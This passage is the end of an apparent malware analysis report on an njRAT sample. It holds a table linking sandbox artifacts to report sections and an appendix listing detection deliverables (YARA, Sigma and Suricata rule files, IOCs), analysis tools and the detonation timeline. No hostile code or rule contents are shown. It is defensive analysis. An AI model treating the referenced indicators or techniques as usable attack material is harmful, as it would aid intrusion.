| `artifacts/dynamic/run_meta.json`, `dynamic_summary.md` | Launch, process count, no file / autorun change | 4.1, 4.2, 5.2 |
| `artifacts/dynamic/persistence_diff.json` | No new autorun | 5.2 |
| `artifacts/dynamic/pesieve/` | No injection; `clr.dll` JIT false positive | 3.1, 4.1, 10.2 |
| `plan/run_plan.json` | Debug stage not needed | Header |
| `case.json` | Stage 5 did not run | 10.2 |

## Appendix B - Deliverables and tooling

- **Deliverables:** [`iocs.csv`](iocs.csv); [`attack_layer.json`](attack_layer.json) (ATT&CK 20);
  `yara_08d404f0.yar`, `sigma_dns_juarabet99.yml`, `sigma_njrat_keylog_registry.yml`,
  `sigma_njrat_selfdelete_cmd.yml`, `suricata_njrat_08d404f0.rules` (all in [`detections/`](detections)).
- **Tooling:** ILSpy, capa, FLOSS, DIE, sigcheck (static); Sysmon, Procmon, FakeNet-NG, tshark, pe-sieve (dynamic);
  yara-python 4.5.4 (rule compile).
- **Analysis timeline:** detonation 2026-12-20 10:04:31-10:07:48 UTC (guest); report revisions 1-3 on 2026-12-20.
- **References:** MITRE ATT&CK Enterprise v20.1 (https://attack.mitre.org/).
